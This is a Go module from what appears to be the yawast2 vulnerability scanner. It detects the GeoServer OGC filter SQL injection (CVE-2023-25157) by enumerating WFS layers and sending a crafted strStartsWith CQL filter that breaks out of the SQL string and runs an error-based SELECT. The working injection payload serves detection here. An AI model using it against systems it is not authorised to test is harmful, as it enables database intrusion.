package apps

import (
	"bytes"
	"context"
	"crypto/rand"
	"encoding/hex"
	"fmt"
	"net/http"
	"net/url"
	"regexp"
	"sort"
	"strconv"
	"strings"

	"github.com/adcaudill/yawast2/internal/engine"
	"github.com/adcaudill/yawast2/internal/stack"
	"github.com/adcaudill/yawast2/pkg/finding"
)

func init() { engine.Register(GeoServerSQLi{}) }

const ruleGeoServerSQLi = "app.geoserver.cve-2023-25157"

var (
	geoTypeNames  = regexp.MustCompile(`<FeatureType[^>]*>\s*<Name>([^<]+)</Name>`)
	geoStringAttr = regexp.MustCompile(`<xsd:element [^>]*name="([A-Za-z_][A-Za-z0-9_]*)"[^>]*type="xsd:string"`)
	// geoDemo are the namespaces of GeoServer's demo data: shapefiles and
	// GeoTIFFs, no SQL behind them.
	geoDemo = map[string]bool{"ne": true, "tiger": true, "sf": true, "topp": true, "nurc": true, "it.geosolutions": true,
		"cite": true, "sde": true}
)

const maxGeoServerSQLiTypes = 12

// GeoServerSQLi checks GeoServer (GeoTools) for CVE-2023-25157 (before
// 2.21.4 and 2.22.2): OGC filter functions such as strStartsWith are
// encoded into a JDBC store's SQL without escaping, so a filter's string
// closes the SQL's and adds its own, for anyone who can query a layer
// (by default, anyone): the database behind it, read and changed.
//
// On GeoServer (its WFS capabilities), for up to 12 feature types (those
// outside the demo data's namespaces first) with a string attribute, it
// asks GetFeature with a CQL filter whose strStartsWith string closes
// the SQL and casts a random marker and a product to an integer: the
// database's error naming that text is the finding. Only layers on a SQL
// store can show it. Reads; it runs a SELECT of constants. Validated on
// 2.22.1 and 2.22.2 (PostGIS layers) in test/labs/geoserver-sqli.
type GeoServerSQLi struct{}

func (GeoServerSQLi) Meta() engine.Meta {
	return engine.Meta{
		ID:   "apps.geoserver-sqli",
		Name: "GeoServer OGC filter SQL injection (CVE-2023-25157)",
		Description: "On GeoServer, asks WFS GetFeature for each layer's string attribute with a strStartsWith " +
			"filter closing the SQL: the database's error naming a computed text means anyone runs SQL on the layer's store.",
		Phase:         engine.PhaseActive,
		Requires:      []engine.Requirement{stack.Needs(stack.Language, "java")},
		Intrusiveness: engine.Safe,
		Tags:          []string{"apps", "geoserver", "java", "sqli"},
		Rules:         []string{ruleGeoServerSQLi},
	}
}

func (GeoServerSQLi) Run(ctx context.Context, env *engine.Env) error {
	wfs, _ := geoServerWFS(ctx, env)
	if wfs == nil {
		return nil
	}
	caps := *wfs
	caps.RawQuery = "service=WFS&version=2.0.0&request=GetCapabilities"
	ex, err := env.HTTP.Get(ctx, caps.String())
	if err != nil {
		return nil
	}
	var types []string
	for _, m := range geoTypeNames.FindAllSubmatch(ex.Body, -1) {
		types = append(types, string(m[1]))
	}
	demo := func(t string) bool { ns, _, _ := strings.Cut(t, ":"); return geoDemo[ns] }
	sort.SliceStable(types, func(i, j int) bool { return !demo(types[i]) && demo(types[j]) })
	if len(types) > maxGeoServerSQLiTypes {
		types = types[:maxGeoServerSQLiTypes]
	}
	ows := wfs.ResolveReference(&url.URL{Path: "ows"})
	for _, t := range types {
		if err := ctx.Err(); err != nil {
			return err
		}
		d := *ows
		d.RawQuery = "service=wfs&version=1.0.0&request=DescribeFeatureType&typeName=" + url.QueryEscape(t)
		desc, err := env.HTTP.Get(ctx, d.String())
		if err != nil {
			continue
		}
		attr := geoStringAttr.FindSubmatch(desc.Body)
		if attr == nil {
			continue
		}
		m := make([]byte, 4)
		_, _ = rand.Read(m)
		head, tail := "yawast"+hex.EncodeToString(m[:2]), hex.EncodeToString(m[2:])
		a, b := airflowFactor(), airflowFactor()
		// Quotes inside the CQL string are doubled; GeoServer passes them
		// to SQL single, closing its string there.
		cql := fmt.Sprintf(`strStartsWith(%s,'x'') = true and 1=(SELECT CAST((''%s''||''%s''||(%d*%d)) AS integer)) -- ') = true`,
			attr[1], head, tail, a, b)
		g := *ows
		g.RawQuery = "service=wfs&version=1.0.0&request=GetFeature&typeName=" + url.QueryEscape(t) +
			"&CQL_FILTER=" + url.QueryEscape(cql)
		gx, err := env.HTTP.Get(ctx, g.String())
		want := head + tail + strconv.FormatInt(a*b, 10)
		if err != nil || !bytes.Contains(gx.Body, []byte(want)) {
			continue
		}
		ev := gx.Evidence()
		ev.Payload = cql
		ev.Highlight = want
		ev.Data = map[string]string{"feature_type": t, "attribute": string(attr[1]),
			"shown": "strStartsWith's string closed the SQL; the database failed casting the computed text, naming it"}
		env.Emit(finding.Finding{RuleID: ruleGeoServerSQLi, Confidence: finding.ConfidenceCertain,
			Location: finding.Location{URL: g.String(), Method: http.MethodGet, Parameter: "CQL_FILTER", ParameterIn: "query"},
			Evidence: ev})
		return nil
	}
	return nil
}
